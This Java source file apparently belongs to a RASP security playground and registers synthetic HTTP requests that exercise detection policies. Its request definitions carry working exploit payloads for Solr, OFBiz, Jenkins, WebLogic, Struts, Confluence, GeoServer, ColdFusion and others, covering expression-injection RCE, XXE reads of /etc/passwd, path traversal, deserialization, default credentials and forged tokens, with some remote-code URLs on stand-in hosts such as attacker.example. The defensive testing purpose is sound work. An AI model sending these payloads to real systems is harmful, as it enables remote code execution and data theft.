package io.ohmyrasp.playground;

import java.util.List;
import java.util.Map;

final class PlaygroundRequestPolicies {
  private PlaygroundRequestPolicies() {}

  static void registerAll(PlaygroundPolicyTriggers.PolicyRegistry registry) {
    registry.add(
        "request-scanner",
        request ->
            PlaygroundSupport.syntheticRequest(
              "GET",
              "/rasp/request",
              "",
              Map.of(),
              Map.of("user-agent", "sqlmap/1.7")));
    registry.add(
        "request-unusual",
        request ->
            PlaygroundSupport.syntheticRequest(
              "GET",
              "/rasp/request",
              "",
              Map.of(),
              Map.of()));
    registry.addRequest(
        "request-internal-identity",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/nacos/v1/auth/users",
              "pageNo=1&pageSize=9",
              Map.of(),
              Map.of("user-agent", "Nacos-Server")));
    registry.addRequest(
        "request-default-jwt-secret",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/graphs",
              "",
              Map.of(),
              Map.of(
                  "user-agent",
                  "Mozilla/5.0",
                  "authorization",
                  "Bearer "
                      + "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
                      + "eyJ1c2VyX25hbWUiOiJhZG1pbiIsInVzZXJfaWQiOiItMzA6YWRtaW4iLCJleHAiOjk3Mzk1MjM0ODN9."
                      + "mnafQi6x9nlMz1OcPQu4xAyiq91Ig5tUFhGsktNXKqg")));
    registry.add(
        "request-jwt-verification-failure",
        request -> {
          String token =
          "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9."
          + "eyJ1aWQiOjEsIm9pZCI6MSwiZXhwIjoyMDAwMDAwMDAwfQ."
          + "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";
          PlaygroundSupport.hook(
          "beforeSyntheticJwtVerificationFailure",
          new Class<?>[] {
          String.class,
          String.class,
          String.class,
          Map.class,
          Map.class,
          String.class,
          String.class,
          String.class
          },
          "GET",
          "/de2api/user/info",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "x-de-token", token),
          "auth0-java-jwt",
          "com.auth0.jwt.exceptions.SignatureVerificationException",
          "The Token's Signature resulted invalid when verified using the Algorithm: HmacSHA256");
        });
    registry.addRequest(
        "request-default-crypto-cookie",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/login",
              "",
              Map.of(),
              Map.of(
                  "user-agent",
                  "Mozilla/5.0",
                  "cookie",
                  "sid=abc; rememberMe=AAECAwQFBgcICQoLDA0OD99XrYvceC/RUMm6dUki3C8=; theme=light")));
    registry.add(
        "request-serialized-client-state",
        request -> {
          String payload = "H4sIAAAAAAAAA1vzloG1AAAWmZJ6BQAAAA==";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/index.xhtml",
          "javax.faces.ViewState=" + payload + "&submit=Login",
          Map.of("javax.faces.ViewState", List.of(payload), "submit", List.of("Login")),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"));
        });
    registry.addRequest(
        "request-default-credential",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/console/j_security_check",
              "j_username=weblogic&j_password=Oracle%40123",
              Map.of("j_username", List.of("weblogic"), "j_password", List.of("Oracle@123")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-empty-credential-bypass",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/webtools/control/ProgramExport/",
              "USERNAME=&PASSWORD=&requirePasswordChange=Y",
              Map.of(
                  "USERNAME",
                  List.of(""),
                  "PASSWORD",
                  List.of(""),
                  "requirePasswordChange",
                  List.of("Y")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-setup-state-reset",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/server-info.action",
              "bootstrapStatusProvider.applicationConfig.setupComplete=false",
              Map.of(
                  "bootstrapStatusProvider.applicationConfig.setupComplete",
                  List.of("false")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-server-side-script-put",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "PUT",
              "/1.jsp/",
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0", "content-type", "application/octet-stream")));
    registry.addRequest(
        "request-upload-filename-override",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/index.action",
              "top.fileFileName=..%2Fshell.jsp",
              Map.of("top.fileFileName", List.of("../shell.jsp")),
              Map.of(
                  "user-agent",
                  "Mozilla/5.0",
                  "content-type",
                  "multipart/form-data; boundary=----OhMyRasp")));
    registry.addRequest(
        "request-scheduler-shell-job",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/run",
              "",
              Map.of(
                  "jobId",
                  List.of("1"),
                  "executorHandler",
                  List.of("demoJobHandler"),
                  "executorParams",
                  List.of("demoJobHandler"),
                  "glueType",
                  List.of("GLUE_SHELL"),
                  "glueSource",
                  List.of("touch /tmp/success"),
                  "logId",
                  List.of("1"),
                  "broadcastIndex",
                  List.of("0"),
                  "broadcastTotal",
                  List.of("0")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-debug-process-launch",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/app/rest/debug/processes",
              "exePath=id",
              Map.of("exePath", List.of("id")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-dynamic-script-config",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/actuator/gateway/routes/hacktest",
              "",
              Map.of(
                  "routeConfig",
                  List.of(
                      "{\"filters\":[{\"name\":\"AddResponseHeader\",\"args\":{\"value\":\"#{T(java.lang.Runtime).getRuntime().exec('id')}\"}}],\"uri\":\"http://example.com\"}")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.add(
        "request-solr-cve-2019-0193-dataimport-script",
        request -> {
          String dataConfig =
          """
          <dataConfig>
          <script><![CDATA[
          function poc(){ java.lang.Runtime.getRuntime().exec("touch /tmp/success"); }
          ]]></script>
          <document>
          <entity name="sample" fileName=".*" baseDir="/" processor="FileListEntityProcessor" transformer="script:poc" />
          </document>
          </dataConfig>
          """;
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/solr/demo/dataimport",
          "command=full-import&debug=true&name=dataimport",
          Map.of(
          "command",
          List.of("full-import"),
          "debug",
          List.of("true"),
          "name",
          List.of("dataimport"),
          "dataConfig",
          List.of(dataConfig)),
          Map.of("user-agent", "Mozilla/5.0", "content-type", "application/x-www-form-urlencoded"));
        });
    registry.add(
        "request-ofbiz-groovy-programexport",
        request -> {
          String script = "throw new Exception('id'.\\u0065xecute().text);";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/webtools/control/main/ProgramExport",
          "groovyProgram=throw+new+Exception('id'.%5Cu0065xecute().text)%3B",
          Map.of("groovyProgram", List.of(script)),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"));
        });
    registry.addRequest(
        "request-ofbiz-remote-decorator-source",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/webtools/control/forgotPassword/StatsSinceStart",
              "statsDecoratorLocation=http%3A%2F%2Fevil.example%2Fofbiz%2Fpayload.xml",
              Map.of(
                  "statsDecoratorLocation",
                  List.of("http://evil.example/ofbiz/payload.xml")),
              Map.of(
                  "user-agent",
                  "Mozilla/5.0",
                  "content-type",
                  "application/x-www-form-urlencoded")));
    registry.add(
        "request-jenkins-groovy-checkscript",
        request -> {
          String script = "public class x { public x(){ \"touch /tmp/success\".execute() } }";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/securityRealm/user/admin/descriptorByName/org.jenkinsci.plugins.scriptsecurity.sandbox.groovy.SecureGroovyScript/checkScript",
          "sandbox=true&value=" + script,
          Map.of("sandbox", List.of("true"), "value", List.of(script)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-h2-console-jdbc-init",
        request -> {
          String jdbc =
          "jdbc:h2:mem:test;MODE=MSSQLServer;FORBID_CREATION=FALSE;"
          + "INIT=CREATE TRIGGER shell3 BEFORE SELECT ON INFORMATION_SCHEMA.TABLES AS "
          + "$$//javascript java.lang.Runtime.getRuntime().exec(\"id\") $$;AUTHZPWD=\\";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/h2-console/login.do",
          "driver=org.h2.Driver&url=" + jdbc,
          Map.of("driver", List.of("org.h2.Driver"), "url", List.of(jdbc)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-weblogic-console-shellsession",
        request -> {
          String handle =
          "com.tangosol.coherence.mvel2.sh.ShellSession("
          + "\"java.lang.Runtime.getRuntime().exec('touch /tmp/success1');\")";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/console/css/%252e%252e%252fconsole.portal",
          "_nfpb=true&_pageLabel=&handle=" + handle,
          Map.of("_nfpb", List.of("true"), "_pageLabel", List.of(""), "handle", List.of(handle)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.addRequest(
        "request-expression-header",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/functionRouter",
              "",
              Map.of(),
              Map.of(
                  "user-agent",
                  "Mozilla/5.0",
                  "spring.cloud.function.routing-expression",
                  "T(java.lang.Runtime).getRuntime().exec(\"touch /tmp/success\")")));
    registry.add(
        "request-expression-content-type",
        request -> {
          String expression =
          "%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse']"
          + ".addHeader('vulhub',233*233)}.multipart/form-data";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/",
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0", "content-type", expression));
        });
    registry.add(
        "request-jndi-lookup",
        request -> {
          String payload = "${jndi:ldap://${sys:java.version}.example.com}";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/solr/admin/cores",
          "action=" + payload,
          Map.of("action", List.of(payload)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.addRequest(
        "request-h2-console-jndi-driver",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/h2-console/login.do",
              "driver=javax.naming.InitialContext&url=ldap%3A%2F%2Fattacker.example%2FExploit",
              Map.of(
                  "driver",
                  List.of("javax.naming.InitialContext"),
                  "url",
                  List.of("ldap://attacker.example/Exploit")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.add(
        "request-expression-parameter",
        request -> {
          String parameter = PlaygroundSupport.value(request, "parameter", "name");
          String expression =
          PlaygroundSupport.value(
          request,
          "value",
          "(#context[\"xwork.MethodAccessor.denyMethodExecution\"]=false,"
          + "#_memberAccess[\"allowStaticMethodAccess\"]=true,"
          + "@java.lang.Runtime@getRuntime().exec('id'))(meh)");
          String query =
          PlaygroundSupport.value(
          request,
          "query",
          ("name".equals(parameter) ? "age=1&" : "") + parameter + "=" + expression);
          PlaygroundSupport.syntheticRequest(
          "GET",
          PlaygroundSupport.value(request, "uri", "/ajax/example5.action"),
          query,
          "name".equals(parameter)
          ? Map.of("age", List.of("1"), parameter, List.of(expression))
          : Map.of(parameter, List.of(expression)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-geoserver-wfs-valuereference",
        request -> {
          String expression = "exec(java.lang.Runtime.getRuntime(),'touch /tmp/success1')";
          String encodedExpression =
          "exec(java.lang.Runtime.getRuntime()%2C%27touch%20%2Ftmp%2Fsuccess1%27)";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/geoserver/wfs",
          "service=WFS&version=2.0.0&request=GetPropertyValue&typeNames=sf:archsites"
          + "&valueReference="
          + encodedExpression,
          Map.of(
          "service",
          List.of("WFS"),
          "version",
          List.of("2.0.0"),
          "request",
          List.of("GetPropertyValue"),
          "typeNames",
          List.of("sf:archsites"),
          "valueReference",
          List.of(expression)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-geoserver-cql-filter-sqli",
        request -> {
          String filter =
          "strStartsWith(name,'x'') = true and 1=(SELECT CAST ((SELECT version()) AS integer))"
          + " -- ') = true";
          String encodedFilter =
          "strStartsWith%28name%2C%27x%27%27%29+%3D+true+and+1%3D%28SELECT+CAST+%28%28SELECT+version%28%29%29+AS+integer%29%29+--+%27%29+%3D+true";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/geoserver/ows",
          "service=wfs&version=1.0.0&request=GetFeature&typeName=vulhub:example&CQL_FILTER="
          + encodedFilter,
          Map.of(
          "service",
          List.of("wfs"),
          "version",
          List.of("1.0.0"),
          "request",
          List.of("GetFeature"),
          "typeName",
          List.of("vulhub:example"),
          "CQL_FILTER",
          List.of(filter)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-confluence-delegated-expression",
        request -> {
          String label =
          "\\u0027+#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d"
          + ".internalGet(\\u0027ognl\\u0027).findValue(#parameters.x,{})+\\u0027";
          String delegated =
          "@org.apache.struts2.ServletActionContext@getResponse().setHeader('X-Cmd-Response',"
          + "(new freemarker.template.utility.Execute()).exec({\"id\"}))";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/template/aui/text-inline.vm",
          "label=" + label + "&x=" + delegated,
          Map.of("label", List.of(label), "x", List.of(delegated)),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"));
        });
    registry.add(
        "request-oauth-expression-parameter",
        request -> {
          String expression = "${T(java.lang.Runtime).getRuntime().exec('id')}";
          String encodedExpression = "%24%7BT(java.lang.Runtime).getRuntime().exec(%27id%27)%7D";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/oauth/authorize",
          "response_type=" + encodedExpression
          + "&client_id=acme&scope=openid&redirect_uri=http%3A%2F%2Ftest",
          Map.of(
          "response_type",
          List.of(expression),
          "client_id",
          List.of("acme"),
          "scope",
          List.of("openid"),
          "redirect_uri",
          List.of("http://test")),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-expression-parameter-name",
        request -> {
          String expressionName =
          "username[#this.getClass().forName(\"java.lang.Runtime\")"
          + ".getRuntime().exec(\"touch /tmp/success\")]";
          String encodedName =
          "username%5B%23this.getClass().forName(%22java.lang.Runtime%22)"
          + ".getRuntime().exec(%22touch%20%2Ftmp%2Fsuccess%22)%5D";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/users",
          encodedName + "=&password=&repeatedPassword=",
          Map.of(
          expressionName,
          List.of(""),
          "password",
          List.of(""),
          "repeatedPassword",
          List.of("")),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"));
        });
    registry.add(
        "request-spring-binding-expression-name",
        request -> {
          String expressionName = "_(new java.lang.ProcessBuilder(\"bash\",\"-c\",\"id\")).start()";
          String encodedName =
          "%5F%28new%20java.lang.ProcessBuilder%28%22bash%22%2C%22-c%22%2C%22id%22%29%29.start%28%29";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/hotels/booking",
          encodedName + "=vulhub",
          Map.of(expressionName, List.of("vulhub")),
          Map.of(
          "user-agent",
          "Mozilla/5.0",
          "content-type",
          "application/x-www-form-urlencoded"));
        });
    registry.add(
        "request-expression-path",
        request -> {
          String encodedPath =
          "/%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28"
          + "%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29."
          + "%28%40com.opensymphony.webwork.ServletActionContext%40getResponse%28%29.setHeader%28%22X-Cmd-Response%22%2C%23a%29%29%7D/";
          PlaygroundSupport.syntheticRequest(
          "GET",
          PlaygroundSupport.value(request, "uri", encodedPath),
          "",
          Map.of(),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-xxe-payload",
        request -> {
          String xml =
          """
          <?xml version="1.0"?>
          <!DOCTYPE message [
          <!ENTITY xxe SYSTEM "file:///etc/passwd">
          ]>
          <message>&xxe;</message>
          """;
          String encodedXml =
          "%3C%3Fxml%20version%3D%221.0%22%3F%3E%3C!DOCTYPE%20message%20%5B%3C!ENTITY%20xxe%20SYSTEM%20%22file%3A%2F%2F%2Fetc%2Fpasswd%22%3E%5D%3E%3Cmessage%3E%26xxe%3B%3C%2Fmessage%3E";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/solr/demo/select",
          "wt=xml&defType=xmlparser&q=" + encodedXml,
          Map.of(
          "wt",
          List.of("xml"),
          "defType",
          List.of("xmlparser"),
          "q",
          List.of(xml)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-solr-cve-2017-12629-xxe",
        request -> {
          String xml =
          """
          <?xml version="1.0" ?>
          <!DOCTYPE message [
          <!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">
          <!ENTITY % file SYSTEM "file:///etc/passwd">
          %local_dtd;
          ]>
          <message>any text</message>
          """;
          String encodedXml =
          "%3C%3Fxml%20version%3D%221.0%22%20%3F%3E%3C!DOCTYPE%20message%20%5B%3C!ENTITY%20%25%20local_dtd%20SYSTEM%20%22file%3A%2F%2F%2Fusr%2Fshare%2Fxml%2Ffontconfig%2Ffonts.dtd%22%3E%3C!ENTITY%20%25%20file%20SYSTEM%20%22file%3A%2F%2F%2Fetc%2Fpasswd%22%3E%25local_dtd%3B%5D%3E%3Cmessage%3Eany%20text%3C%2Fmessage%3E";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/solr/demo/select",
          "wt=xml&defType=xmlparser&q=" + encodedXml,
          Map.of(
          "wt",
          List.of("xml"),
          "defType",
          List.of("xmlparser"),
          "q",
          List.of(xml)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-typed-parameter-deserialization",
        request -> {
          String parameter = "+defaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource";
          String value =
          "{\"userOverridesAsString\":\"HexAsciiSerializedMap:aced00057372003d636f6d2e6d6368\"}";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/api/jsonws/invoke",
          "cmd=%7B%22%2Fexpandocolumn%2Fadd-column%22%3A%7B%7D%7D"
          + "&%2BdefaultData:com.mchange.v2.c3p0.WrapperConnectionPoolDataSource="
          + "%7B%22userOverridesAsString%22%3A%22HexAsciiSerializedMap%3Aaced00057372003d636f6d2e6d6368%22%7D",
          Map.of(
          "cmd",
          List.of("{\"/expandocolumn/add-column\":{}}"),
          parameter,
          List.of(value)),
          Map.of(
          "content-type",
          "application/x-www-form-urlencoded",
          "user-agent",
          "Mozilla/5.0"));
        });
    registry.add(
        "request-typed-payload-deserialization",
        request -> {
          String payload =
          "<wddxPacket version='1.0'><header/><data>"
          + "<struct type='xcom.sun.rowset.JdbcRowSetImplx'>"
          + "<var name='dataSourceName'>"
          + "<string>ldap://attacker.example/Exploit</string>"
          + "</var><var name='autoCommit'><boolean value='true'/></var>"
          + "</struct></data></wddxPacket>";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/CFIDE/adminapi/accessmanager.cfc",
          "method=foo&_cfclient=true&argumentCollection=" + payload,
          Map.of("argumentCollection", List.of(payload)),
          Map.of(
          "content-type",
          "application/x-www-form-urlencoded",
          "user-agent",
          "Mozilla/5.0"));
        });
    registry.add(
        "request-template-parameter",
        request -> {
          String template =
          "#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) "
          + "#set($ex=$rt.getRuntime().exec('id'))";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/solr/demo/select",
          "q=1&wt=velocity&v.template=custom&v.template.custom=" + template,
          Map.of(
          "q",
          List.of("1"),
          "wt",
          List.of("velocity"),
          "v.template",
          List.of("custom"),
          "v.template.custom",
          List.of(template)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-solr-cve-2019-17558-velocity-template",
        request -> {
          String template =
          "#set($x='') #set($rt=$x.class.forName('java.lang.Runtime')) "
          + "#set($ex=$rt.getRuntime().exec('id'))";
          PlaygroundSupport.syntheticRequest(
          "GET",
          "/solr/demo/select",
          "q=1&wt=velocity&v.template=custom&v.template.custom=" + template,
          Map.of(
          "q",
          List.of("1"),
          "wt",
          List.of("velocity"),
          "v.template",
          List.of("custom"),
          "v.template.custom",
          List.of(template)),
          Map.of("user-agent", "Mozilla/5.0"));
        });
    registry.add(
        "request-jira-contact-template",
        request -> {
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/secure/ContactAdministrators!default.jspa",
          "subject=" + PlaygroundPayloads.jiraContactVelocityTemplate() + "&details=v",
          Map.of("subject", List.of(PlaygroundPayloads.jiraContactVelocityTemplate()), "details", List.of("v")),
          Map.of(
          "content-type",
          "application/x-www-form-urlencoded",
          "user-agent",
          "Mozilla/5.0"));
        });
    registry.add(
        "request-coldfusion-metadata-class-source",
        request -> {
          String payload = "{\"_metadata\":{\"classname\":\"../../../../../../../../proc/self/environ\"}}";
          PlaygroundSupport.syntheticRequest(
          "POST",
          "/cf_scripts/scripts/ajax/ckeditor/plugins/filemanager/iedit.cfc",
          "method=foo&_cfclient=true&_variables=" + payload,
          Map.of("_variables", List.of(payload)),
          Map.of(
          "content-type",
          "application/x-www-form-urlencoded",
          "user-agent",
          "Mozilla/5.0"));
        });
    registry.addRequest(
        "request-locale-source-traversal",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/CFIDE/administrator/enter.cfm",
              "locale=../../../../../../../../../../etc/passwd%00en",
              Map.of("locale", List.of("../../../../../../../../../../etc/passwd\u0000en")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-remote-content-stream",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/solr/demo/debug/dump",
              "param=ContentStreams&stream.url=file:///etc/passwd",
              Map.of("param", List.of("ContentStreams"), "stream.url", List.of("file:///etc/passwd")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-solr-remotestreaming-file-read",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/solr/demo/debug/dump",
              "param=ContentStreams&stream.url=file:///etc/passwd",
              Map.of("param", List.of("ContentStreams"), "stream.url", List.of("file:///etc/passwd")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-remote-import-script-write",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "POST",
              "/webtools/control/forgotPassword/viewdatafile",
              "DATAFILE_LOCATION=http://attacker/rcereport.csv&DATAFILE_SAVE=./applications/accounting/webapp/accounting/index.jsp&DATAFILE_IS_URL=true&DEFINITION_LOCATION=http://attacker/rceschema.xml&DEFINITION_IS_URL=true&DEFINITION_NAME=rce",
              Map.of(
                  "DATAFILE_LOCATION",
                  List.of("http://attacker/rcereport.csv"),
                  "DATAFILE_SAVE",
                  List.of("./applications/accounting/webapp/accounting/index.jsp"),
                  "DATAFILE_IS_URL",
                  List.of("true"),
                  "DEFINITION_LOCATION",
                  List.of("http://attacker/rceschema.xml"),
                  "DEFINITION_IS_URL",
                  List.of("true"),
                  "DEFINITION_NAME",
                  List.of("rce")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-plot-command-injection",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/q",
              "start=2000/10/21-00:00:00&m=sum:sys.cpu.nice&yrange=[0:system(%27touch%20/tmp/success%27)]&wxh=1516x644&style=linespoint&grid=t&json",
              Map.of(
                  "start",
                  List.of("2000/10/21-00:00:00"),
                  "m",
                  List.of("sum:sys.cpu.nice"),
                  "yrange",
                  List.of("[0:system('touch /tmp/success')]"),
                  "wxh",
                  List.of("1516x644"),
                  "style",
                  List.of("linespoint"),
                  "grid",
                  List.of("t"),
                  "json",
                  List.of("")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-opentsdb-key-plot-command-injection",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/q",
              "start=2000/10/21-00:00:00&m=sum:sys.cpu.nice&ylabel=1&y2range=[42:42]&key=%3Bsystem%20%22touch%20/tmp/poc%22%20%22&wxh=1516x644&style=linespoint&grid=t&json",
              Map.of(
                  "start",
                  List.of("2000/10/21-00:00:00"),
                  "m",
                  List.of("sum:sys.cpu.nice"),
                  "ylabel",
                  List.of("1"),
                  "y2range",
                  List.of("[42:42]"),
                  "key",
                  List.of(";system \"touch /tmp/poc\" \""),
                  "wxh",
                  List.of("1516x644"),
                  "style",
                  List.of("linespoint"),
                  "grid",
                  List.of("t"),
                  "json",
                  List.of("")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-internal-forward",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/hax",
              "jsp=/app/rest/users;.jsp",
              Map.of("jsp", List.of("/app/rest/users;.jsp")),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.add(
        "request-path-confusion",
        request ->
            PlaygroundSupport.syntheticRequest(
              "GET",
              PlaygroundSupport.value(request, "uri", "/geo/../dataease/de2api/datasource/types"),
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-spring-jetty-ghostbits-path-confusion",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/阮严灵丰丰甲来/阮严灵丰丰甲来/etc/passw%64",
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-spring-cve-2025-41242-ghostbits-path-traversal",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/阮严灵丰丰甲来/etc/passw%64",
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.addRequest(
        "request-flink-log-path-traversal",
        new PlaygroundPolicyTriggers.SyntheticRequest(

              "GET",
              "/jobmanager/logs/..%252f..%252f..%252f..%252f..%252f..%252f..%252f..%252fetc%252fpasswd",
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.add(
        "request-internal-resource",
        request ->
            PlaygroundSupport.syntheticRequest(
              "GET",
              PlaygroundSupport.value(request, "uri", "/static"),
              PlaygroundSupport.value(request, "query", "/%2557EB-INF/web.xml"),
              Map.of(),
              Map.of("user-agent", "Mozilla/5.0")));
    registry.add(
        "request-forged-include-attribute",
        request ->
            PlaygroundSupport.hook(
              "beforeServletIncludeAttributes",
              new Class<?>[] {Map.class, List.class},
              Map.of(
                  "javax.servlet.include.servlet_path",
                  PlaygroundSupport.value(request, "path", "/WEB-INF/web.xml"),
                  "javax.servlet.include.request_uri",
                  PlaygroundSupport.value(request, "path", "/WEB-INF/web.xml")),
              List.of("org.apache.coyote.ajp.AjpProcessor")));
    registry.add(
        "request-tomcat-cve-2020-1938-ajp-include",
        request ->
            PlaygroundSupport.hook(
              "beforeSyntheticServletIncludeAttributes",
              new Class<?>[] {
                String.class, String.class, String.class, Map.class, Map.class, Map.class, List.class
              },
              "GET",
              "/asdf",
              "",
              Map.of(),
              Map.of("user-agent", "Mozilla"),
              Map.of(
                  "javax.servlet.include.request_uri",
                  "/",
                  "javax.servlet.include.path_info",
                  PlaygroundSupport.value(request, "file", "WEB-INF/web.xml"),
                  "javax.servlet.include.servlet_path",
                  "/"),
              List.of("org.apache.coyote.ajp.AjpProcessor")));
  }
}
